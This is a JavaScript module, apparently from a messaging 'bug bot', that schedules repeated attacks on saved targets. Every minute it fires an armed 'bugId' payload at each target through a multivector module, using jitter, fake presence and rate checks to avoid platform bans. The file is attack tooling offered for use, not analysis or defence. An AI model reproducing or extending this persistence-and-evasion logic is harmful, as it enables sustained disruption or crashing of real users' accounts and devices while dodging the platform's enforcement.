// UPGRADE2
const fs = require('fs');
const path = require('path');
const STATE = path.join(__dirname, 'persistence-state.json');
const antiban = require('./antiban-lite');

let _sock = null;
let _timer = null;
const INTERVAL_MS = 60000;

function load(){ try{return JSON.parse(fs.readFileSync(STATE,'utf8'))||{targets:{}};}catch{return {targets:{}};} }
function save(d){ try{fs.writeFileSync(STATE, JSON.stringify(d,null,2));}catch{} }

function mark(target, bugId){
  const d=load(); d.targets[target]={bugId, armedAt:Date.now()}; save(d);
  console.log(`[persist] armed ${target} → ${bugId}`);
}
function unmark(target){
  const d=load(); delete d.targets[target]; save(d);
  console.log(`[persist] disarmed ${target}`);
}
function list(){ return load().targets; }

async function tick(){
  if(!_sock) return;
  const d=load();
  const targets=Object.entries(d.targets);
  if(!targets.length) return;
  for(const [target, info] of targets){
    const tc=antiban.canHitTarget(target);
    if(!tc.ok) continue;
    try{
      await antiban.jitter(500,1500);
      await antiban.presence(_sock,target);
      const mv=require('./multivector');
      await mv.fireMultiWithRetry(_sock, info.bugId, [target], null);
      antiban.markHitTarget(target);
      info.lastFire=Date.now();
      save(d);
    }catch(e){ console.error(`[persist] ${target}: ${e.message}`); }
  }
}

function start(sock){
  _sock=sock;
  if(_timer) return;
  _timer=setInterval(tick, INTERVAL_MS);
  console.log('[persist] engine started');
}
function stop(){ if(_timer){clearInterval(_timer);_timer=null;} }

module.exports = { mark, unmark, list, start, stop, load };
